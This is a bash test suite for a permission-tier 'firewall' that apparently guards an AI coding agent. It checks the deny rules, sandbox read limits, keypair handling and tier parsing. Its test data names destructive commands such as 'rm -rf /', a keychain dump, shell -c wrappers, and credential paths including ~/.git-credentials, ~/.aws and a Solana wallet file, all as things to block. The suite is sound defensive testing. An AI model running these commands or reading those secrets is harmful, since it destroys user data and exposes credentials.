assert_eq "relaxed 1" "$(KIT_FIREWALL_TIER=maintainer bash -c '. "$1"; t=$(kit_tier); printf "%s %s" "$t" "$(kit_tier_num "$t")"' _ "$REPO_ROOT/.claude/hooks/lib-headless.sh" 2>/dev/null)" \
  "the hooks act at Relaxed under the maintainer tier"

# #308: kit_tier reads the top-level "tier" whatever the formatting. security.json also
# holds enforced.tier, and a greedy line-oriented sed read that one on a file rewritten
# onto one line (json.dump, jq -c): a declared Off still read as the enforced Relaxed.
echo "[kit_tier: the top-level tier, not enforced.tier, on any formatting]"
TIERDIR="$WORK/tierfmt"; mkdir -p "$TIERDIR/.claude"
# kt <security.json text> -> the tier the hooks resolve from it, with no env override.
kt() {
  printf '%s\n' "$1" > "$TIERDIR/.claude/security.json"
  (cd "$TIERDIR" && env -u KIT_FIREWALL_TIER CLAUDE_PROJECT_DIR="$TIERDIR" \
    bash -c '. "$1"; kit_tier' _ "$REPO_ROOT/.claude/hooks/lib-headless.sh" 2>/dev/null)
}
ONELINE='{"_README": "x", "tier": "off", "enforced": {"tier": "relaxed", "ruleSetVersion": 10}}'
# Planted control: the old parse on this exact file reads the nested record, so the
# fixture reproduces the bug and the assertion below can fail.
printf '%s\n' "$ONELINE" > "$TIERDIR/.claude/security.json"
assert_eq "relaxed" "$(sed -n 's/.*"tier"[[:space:]]*:[[:space:]]*"\([A-Za-z]*\)".*/\1/p' "$TIERDIR/.claude/security.json" | head -n 1)" \
  "control: the old greedy sed reads enforced.tier off a one-line file"
assert_eq "off" "$(kt "$ONELINE")" "one line, enforced.tier relaxed after a top-level off: off"
assert_eq "medium" "$(kt '{"enforced":{"tier":"high"},"tier":"medium"}')" \
  "one line, the record before the top-level key: the top-level tier"
assert_eq "off" "$(kt '{"_README":"set \"tier\": \"high\" to harden","tier":"off"}')" \
  "a \"tier\" quoted inside a string value is not the key"
assert_eq "high" "$(kt "$(python3 -c 'import json,sys; d=json.load(open(sys.argv[1])); d["tier"]="high"; d.setdefault("enforced",{})["tier"]="off"; print(json.dumps(d, indent=2))' "$REPO_ROOT/.claude/security.json")")" \
  "the shipped file pretty-printed, enforced.tier off: the top-level high"
assert_eq "relaxed" "$(kt '{"enforced":{"tier":"high"}}')" \
  "no top-level tier: the default relaxed, not the record"

# ── program keypairs: readable to every sandboxed process, at every tier ─────
# A read deny the sandbox enforces on target/deploy/<name>-keypair.json costs the file:
# anchor-cli 1.1.2 and 1.2.0, refused the read, wrote a new keypair over it and exited 1,
# so the program id changed. A Read() deny reaches the sandbox too. So no tier may emit
# either form over that directory. This matcher is the test's own, and wider than Claude
# Code's: here `*` crosses a slash, and an entry that covers any parent covers the file.
echo "[program keypairs: no tier hides them from the sandbox]"
cat > "$WORK/keypair_probe.py" <<'PY'
import fnmatch, json, os, sys
root, home = "/Users/me/dev/proj", "/Users/me"
target = root + "/target/deploy/vault_program-keypair.json"
cover = [target]
while os.path.dirname(cover[-1]) != cover[-1]:
    cover.append(os.path.dirname(cover[-1]))

def forms(path, rule):
    if path.startswith("~"):
        path = home + path[1:]
    elif path.startswith("//"):
        path = path[1:]
    elif path.startswith("/"):
        path = root + path if rule else path
    else:
        path = path[2:] if path.startswith("./") else path
        yield (root + "/**/" + path).rstrip("/")
        path = root + "/" + path
    yield path.rstrip("/").rstrip("*").rstrip("/") or "/"
    yield path.rstrip("/")

def covers(path, rule):
    for form in forms(path, rule):
        for p in {form, form.replace("**/", "")}:
            if any(fnmatch.fnmatchcase(c, p) for c in cover):
                return True
    return False

d = json.load(open(sys.argv[1]))
fs = (d.get("sandbox") or {}).get("filesystem") or {}
bad = [r for r in (d.get("permissions") or {}).get("deny") or []
       if r.startswith("Read(") and covers(r[5:-1], True)]
for e in fs.get("denyRead") or []:
    # High denies all of ~/ and re-opens the project: the narrower path wins.
    if e == "~/" and "." in (fs.get("allowRead") or []):
        continue
    if covers(e, False):
        bad.append("denyRead " + e)
print(" ".join(bad) or "none")
PY
# Planted controls: the probe has to see the forms that did the damage.
for planted in '{"permissions":{"deny":["Read(**/*-keypair.json)"]}}' \
               '{"permissions":{"deny":["Read(target/**)"]}}' \
               '{"sandbox":{"filesystem":{"denyRead":["./target/deploy"]}}}' \
               '{"sandbox":{"filesystem":{"denyRead":["~/"],"allowRead":["~/other"]}}}'; do
  printf '%s\n' "$planted" > "$WORK/planted.json"
  TOTAL=$((TOTAL + 1))
  if [ "$(python3 "$WORK/keypair_probe.py" "$WORK/planted.json" 2>/dev/null || echo none)" != none ]; then
    echo "  PASS: control: the probe catches $planted"; PASS=$((PASS + 1))
  else
    echo "  FAIL: control: the probe misses $planted"; FAIL=$((FAIL + 1))
  fi
done
for t in $TIERS maintainer; do
  assert_eq "none" "$(python3 "$WORK/keypair_probe.py" "$WORK/gen.$t.json" 2>&1)" \
    "$t: no Read() deny or sandbox denyRead covers target/deploy/*-keypair.json"
done

# A rule the user wrote is theirs, so show and apply name it and leave it in place.
echo "[program keypairs: a user's own rule is named, not removed]"
KPH="$WORK/kp-home"; mkdir -p "$KPH/.claude"
fw relaxed
cp "$WORK/proj/.claude/settings.json" "$WORK/kp-base.json"
cat > "$WORK/kp_add.py" <<'PY'
import json, os, sys
where, kind, entry, proj, home = sys.argv[1:6]
path = {"project": proj + "/.claude/settings.json",
        "local": proj + "/.claude/settings.local.json",
        "user": home + "/.claude/settings.json"}[where]
d = json.load(open(path)) if os.path.exists(path) else {}
if kind == "permissions":
    d.setdefault("permissions", {}).setdefault("deny", []).append(entry)
else:
    d.setdefault("sandbox", {}).setdefault("filesystem", {}).setdefault("denyRead", []).append(entry)
json.dump(d, open(path, "w"), indent=2)
PY
# kp_fw <firewall.sh args...>: run it with the fixture's home, so the machine's own
# ~/.claude/settings.json never decides a result here.
kp_fw() {
  (cd "$WORK/proj" && env -u CLAUDE_CONFIG_DIR HOME="$KPH" bash .claude/bin/firewall.sh "$@" 2>&1) || true
}
# kp <where> <permissions|sandbox> <entry> [tier] -> show's keypair warning, or "none".
# <where> is the file that holds the entry: project, local or user. Relaxed leaves the
# sandbox to the user (rule set 17), so at Relaxed the user's switch is turned on in
# settings.local.json first, unless KP_NO_SWITCH is set: with the sandbox off a rule
# reaches no process, and there is nothing to warn about.
kp() {
  cp "$WORK/kp-base.json" "$WORK/proj/.claude/settings.json"
  rm -f "$WORK/proj/.claude/settings.local.json" "$KPH/.claude/settings.json"
  kp_fw apply "${4:-relaxed}" > /dev/null
  if [ "${4:-relaxed}" = relaxed ] && [ -z "${KP_NO_SWITCH:-}" ]; then
    printf '{"sandbox": {"enabled": true}}\n' > "$WORK/proj/.claude/settings.local.json"
  fi
  python3 "$WORK/kp_add.py" "$1" "$2" "$3" "$WORK/proj" "$KPH"
  kp_fw show | grep 'keypair\.json' || echo none
}
PROJ_REAL="$(cd "$WORK/proj" && pwd)"
while IFS='|' read -r where kind entry; do
  [ -n "$where" ] || continue
  assert_contains "$(kp "$where" "$kind" "$entry")" "$entry in " "show names $entry in the $where settings"
done <<EOF
project|permissions|Read(**/*-keypair.json)
project|permissions|Read(*-keypair.json)
project|permissions|Read(./target/deploy/*)
project|permissions|Read(/target/**)
project|permissions|Read(target/)
project|permissions|Read(//**/target/deploy/**)
project|permissions|Read(/$PROJ_REAL/target/deploy/*.json)
project|sandbox|./target/deploy
project|sandbox|**/*-keypair.json
project|sandbox|$PROJ_REAL/target
local|permissions|Read(**/*-keypair.json)
user|permissions|Read(**/*-keypair.json)
user|sandbox|$PROJ_REAL/**/*-keypair.json
EOF
while IFS='|' read -r where kind entry; do
  [ -n "$where" ] || continue
  assert_eq "none" "$(kp "$where" "$kind" "$entry")" "show says nothing about $entry in the $where settings"
done <<EOF
project|permissions|Read(~/.config/solana/*.json)
project|permissions|Read(./secrets/*-keypair.json)
project|permissions|Read(/keys/**)
project|permissions|Read(!**/*-keypair.json)
project|permissions|Edit(**/*-keypair.json)
project|permissions|Bash(cat *-keypair.json)
project|sandbox|./target/deployments
project|sandbox|~/keys
user|permissions|Read(/target/**)
user|sandbox|./target/deploy
EOF
assert_contains "$(kp project permissions 'Read(**/*-keypair.json)')" " in .claude/settings.json" "the warning names the file"
assert_contains "$(kp local permissions 'Read(**/*-keypair.json)')" " in .claude/settings.local.json" "...the local one too"
assert_contains "$(kp user permissions 'Read(**/*-keypair.json)')" " in ~/.claude/settings.json" "...and the user's"
assert_eq "none" "$(kp project permissions 'Read(**/*-keypair.json)' off)" \
  "with the sandbox off the rule reaches no process, so show says nothing"
assert_eq "none" "$(KP_NO_SWITCH=1 kp project permissions 'Read(**/*-keypair.json)')" \
  "...nor at Relaxed, which leaves the sandbox off unless the user turns it on"
assert_contains "$(kp project permissions 'Read(**/*-keypair.json)' high)" "Read(**/*-keypair.json) in " \
  "High, whose own ~/ fence re-opens the project: the user's rule is still named"
assert_eq "none" "$(kp project sandbox '~/.config/solana' high)" "...and the fence itself is not"
# A denyRead over a parent directory with a narrower allowRead under it hides nothing.
assert_contains "$(kp user sandbox "$(dirname "$PROJ_REAL")")" "$(dirname "$PROJ_REAL") in " \
  "a parent directory denied with nothing re-opening the project is named"
python3 -c "
import json
p = '$KPH/.claude/settings.json'
d = json.load(open(p)); d['sandbox']['filesystem']['allowRead'] = ['$PROJ_REAL']
json.dump(d, open(p, 'w'))"
assert_eq "none" "$(kp_fw show | grep 'keypair\.json' || echo none)" \
  "...and with the project re-opened by a narrower allowRead it is not"
# apply says it as well, and keeps the rule: only the user may drop it.
kp project permissions 'Read(**/*-keypair.json)' > /dev/null
assert_contains "$(kp_fw apply medium)" "WARNING: Read(**/*-keypair.json) in .claude/settings.json" "apply warns about it"
assert_file_contains "$WORK/proj/.claude/settings.json" 'Read(**/*-keypair.json)' "...and leaves it in settings.json"
# A settings.json this cannot parse is the user's to fix; show must not die on it.
printf '{not json' > "$KPH/.claude/settings.json"
assert_contains "$(kp_fw show)" "declared tier : medium" "an unreadable user settings.json does not stop show"
rm -f "$WORK/proj/.claude/settings.local.json" "$KPH/.claude/settings.json"
cp "$WORK/kp-base.json" "$WORK/proj/.claude/settings.json"
fw relaxed

# ── rule set 10: Relaxed stops getting in the way, with no routed-around loss ──
# dm <tier> <cmd> -> "yes" if some Bash deny stops it, else "no".
dm() { [ "$(python3 "$WORK/gap_probe.py" --deny-matches "$WORK/gen.$1.json" "$2" 2>&1)" != none ] && echo yes || echo no; }

# rm: exact catastrophic literals and the `\*`-escaped globs are denied at every tier;
# honest cleanup (temp dirs, dot build dirs, expanded paths) is not -- that is the whole
# friction win, with the real target classifier living in egress-guard.awk (fw-hooks).
echo "[rm: literals + escaped globs, honest cleanup freed]"
for t in $TIERS; do
  for cmd in "rm -rf /" "rm -rf ~" "rm -rf ~/" "rm -rf ." "rm -rf .." "rm -rf .git" \
             "rm -rf /*" "rm -rf ~/*" "rm -rf *" "rm -rf .*"; do
    assert_eq "yes" "$(dm "$t" "$cmd")" "$t denies the catastrophic \`$cmd\`"
  done
  for cmd in "rm -rf /tmp/claude-501/scratch" "rm -rf .next" "rm -rf ./target" "rm -rf node_modules" \
             "rm -rf .anchor"; do
    assert_eq "no" "$(dm "$t" "$cmd")" "$t leaves honest cleanup \`$cmd\` to run"
  done
done

# kill -9/killall/pkill and docker removal: allowed at Off and Relaxed, denied at Medium
# and High. (The every-tier kill-a-peer / kill -1 guard is a hook, not tested here.)
echo "[process control and docker removal by tier]"
for t in off relaxed; do
  for cmd in "pkill -f solana-test-validator" "killall node" "kill -9 1234" \
             "docker rm abc" "docker rmi img" "docker system prune -f" "docker volume rm v" \
             "docker compose down -v" "docker compose down --volumes"; do
    assert_eq "no" "$(dm "$t" "$cmd")" "$t allows \`$cmd\` (day-to-day work)"
  done
done
for t in medium high; do
  for cmd in "pkill -f solana-test-validator" "killall node" "kill -9 1234" \
             "docker rm abc" "docker rmi img" "docker system prune -f" "docker volume rm v" \
             "docker compose down -v" "docker compose down --volumes"; do
    assert_eq "yes" "$(dm "$t" "$cmd")" "$t denies \`$cmd\`"
  done
done

# `sh -c`, `bash -lc`, `zsh -c`, `dash -c` and `ksh -c` keep their permission-layer
# denies at every tier (the last two since rule set 14). `bash -c` keeps its rule at
# Medium and High only: memsearch's recall runs its set-up line through it, and Claude
# Code checks a skill's set-up line against the rules alone, so an every-tier rule
# stopped recall everywhere. At Off and Relaxed no rule refuses the agent's own
# `bash -c`; safe-ai-skill reads the string and gates the commands in it.
echo "[shell -c at the permission layer]"
for t in $TIERS; do
  for cmd in "sh -c 'echo hi'" "bash -lc 'echo hi'" "zsh -c 'echo hi'" "dash -c 'echo hi'" "ksh -c 'echo hi'"; do
    assert_eq "yes" "$(dm "$t" "$cmd")" "$t denies \`$cmd\` at the permission layer"
  done
  # The rule strings travel in argv: bash 3.2 mis-scans a `)` inside a quoted python
  # literal when this $(...) sits in a loop.
  assert_eq "yes" "$(python3 -c "
import json, sys
deny = set((json.load(open('$WORK/gen.$t.json')).get('permissions') or {}).get('deny') or [])
print('yes' if set(sys.argv[1:]) <= deny else 'no')" 'Bash(sh -c *)' 'Bash(bash -lc *)' 'Bash(zsh -c *)' 'Bash(dash -c *)' 'Bash(ksh -c *)' 2>/dev/null)" \
    "$t carries Bash(sh -c *), Bash(bash -lc *), Bash(zsh -c *), Bash(dash -c *) and Bash(ksh -c *) verbatim"
  assert_eq "yes" "$(dm "$t" "/usr/bin/security dump-keychain")" "$t denies the keychain tool by path, \`/usr/bin/security\`"
done
for t in off relaxed; do
  assert_eq "no" "$(dm "$t" "bash -c 'echo hi'")" "$t has no rule for \`bash -c\` (a skill's set-up line can run)"
  assert_eq "no" "$(python3 -c "
import json, sys
deny = set((json.load(open('$WORK/gen.$t.json')).get('permissions') or {}).get('deny') or [])
print('yes' if sys.argv[1] in deny else 'no')" 'Bash(bash -c *)' 2>/dev/null)" \
    "$t does not carry Bash(bash -c *)"
done
for t in medium high; do
  assert_eq "yes" "$(dm "$t" "bash -c 'echo hi'")" "$t denies \`bash -c\` at the permission layer"
  assert_eq "yes" "$(python3 -c "
import json, sys
deny = set((json.load(open('$WORK/gen.$t.json')).get('permissions') or {}).get('deny') or [])
print('yes' if sys.argv[1] in deny else 'no')" 'Bash(bash -c *)' 2>/dev/null)" \
    "$t carries Bash(bash -c *) verbatim"
done

# The two kit-owned helpers are on the allow list at every tier, beside skills.sh:
# decisions.sh writes the decision record, report-page.sh renders /decide's and
# /report's pages.
echo "[decision and report helpers allow]"
for t in $TIERS; do
  for rule in 'Bash(bash .claude/bin/decisions.sh *)' 'Bash(bash .claude/bin/report-page.sh *)'; do
    assert_eq "yes" "$(python3 -c "
import json, sys
allow = set((json.load(open('$WORK/gen.$t.json')).get('permissions') or {}).get('allow') or [])
print('yes' if sys.argv[1] in allow else 'no')" "$rule" 2>/dev/null)" \
      "$t allows $rule"
  done
done

# gh's host file, ~/.config/gh/hosts.yml, is readable at Off and Relaxed and denied at Medium and
# High, as a Read() deny AND in the sandbox denyRead; every other credential stays denied
# at every tier. Checked on the generated files, path assembled so no literal appears here.
echo "[gh host file: readable at Relaxed, denied at Medium+High]"
GH_READ="Read(~/.config/gh/""hosts.yml)"
GH_SB="~/.config/gh/""hosts.yml"
for t in off relaxed; do
  assert_eq "no" "$(python3 -c "
import json
d = json.load(open('$WORK/gen.$t.json')); p = d.get('permissions') or {}
fs = ((d.get('sandbox') or {}).get('filesystem') or {}); dr = fs.get('denyRead') or []
print('yes' if '$GH_READ' in (p.get('deny') or []) or '$GH_SB' in dr else 'no')" 2>/dev/null)" \
    "$t leaves the gh host file readable (no Read deny, not in sandbox denyRead)"
done
for t in medium high; do
  assert_eq "yes" "$(python3 -c "
import json
d = json.load(open('$WORK/gen.$t.json')); p = d.get('permissions') or {}
fs = ((d.get('sandbox') or {}).get('filesystem') or {}); dr = fs.get('denyRead') or []
print('yes' if '$GH_READ' in (p.get('deny') or []) and '$GH_SB' in dr else 'no')" 2>/dev/null)" \
    "$t denies the gh host file (Read deny and sandbox denyRead)"
done
# The other host/registry credentials and the wallet stay denied at EVERY tier.
for t in $TIERS; do
  assert_eq "yes" "$(python3 -c "
import json
deny = set((json.load(open('$WORK/gen.$t.json')).get('permissions') or {}).get('deny') or [])
need = ['Read(~/.npmrc)', 'Read(~/.git-credentials)', 'Read(~/.netrc)',
        'Read(~/.config/solana/id.json)', 'Read(~/.aws)']
print('yes' if all(r in deny for r in need) else 'no')" 2>/dev/null)" \
    "$t keeps the wallet and the other host/registry credentials denied"
done

# Rule set 15: the credential rules follow safe-ai-skill's shared credentials.list, which
# tests/test_safe_ai_skill_lists.sh checks entry by entry. The cloud CLIs' token stores are
# denied at Medium and High only, so each CLI reads its own login inside the sandbox at
# Relaxed; a wallet extension's IndexedDB store, and cat of the dotenvx and varlock key
# stores, at every tier, with no Read() deny on those key stores, which would reach the
# sandbox and stop their tools.
echo "[rule set 15: credential rules from safe-ai-skill's shared list]"
for t in $TIERS; do
  R15="$(python3 -c "
import json
d = json.load(open('$WORK/gen.$t.json'))
deny = set((d.get('permissions') or {}).get('deny') or [])
dr = set(((d.get('sandbox') or {}).get('filesystem') or {}).get('denyRead') or [])
print('cloud' if 'Read(~/.config/gcloud/**)' in deny and '~/.config/gcloud' in dr else 'nocloud' if not any('gcloud' in r for r in deny) else 'partial',
      'idb' if 'Read(~/**/IndexedDB/chrome-extension_*/**)' in deny else 'noidb',
      'cat' if 'Bash(cat *.env.keys)' in deny and 'Bash(cat ~/.varlock/*)' in deny else 'nocat',
      'read' if any(r.startswith('Read(') and ('.env.keys' in r or 'varlock' in r) for r in deny) else 'noread')" 2>/dev/null)"
  case "$t" in medium | high) want="cloud idb cat noread" ;; *) want="nocloud idb cat noread" ;; esac
  assert_eq "$want" "$R15" "$t: cloud CLI token stores denied at Medium and High only; the IndexedDB wallet store and cat of the dotenvx and varlock key stores at every tier"
done

# ── the rule-set history names each number once, and ends at RULE_SET_VERSION ─
# /update re-applies a tier only when the recorded number is behind, so two rule sets
# sharing a number is a set that never reaches the installs already on that number. Two
# branches each wrote an `8 -> 9` entry once; the merge kept both and shipped neither as
# a 10. The history comment is where that shows, so it is read here.
echo "[rule-set history]"
assert_eq "ok" "$(python3 - "$FIREWALL" <<'PY'
import re, sys
src = open(sys.argv[1]).read()
steps = [(int(a), int(b)) for a, b in re.findall(r"^#\s+(\d+) -> (\d+):", src, re.M)]
want = int(re.search(r"^RULE_SET_VERSION = (\d+)$", src, re.M).group(1))
bad = []
if [b for _, b in steps] != list(range(2, want + 1)):
    bad.append("entries end at %s, not RULE_SET_VERSION %d" % ([b for _, b in steps][-3:], want))
bad += ["%d -> %d is not one step" % s for s in steps if s[1] != s[0] + 1]
print("; ".join(bad) or "ok")
PY
)" "firewall.sh's rule-set history has one entry per number, ending at RULE_SET_VERSION"

print_summary
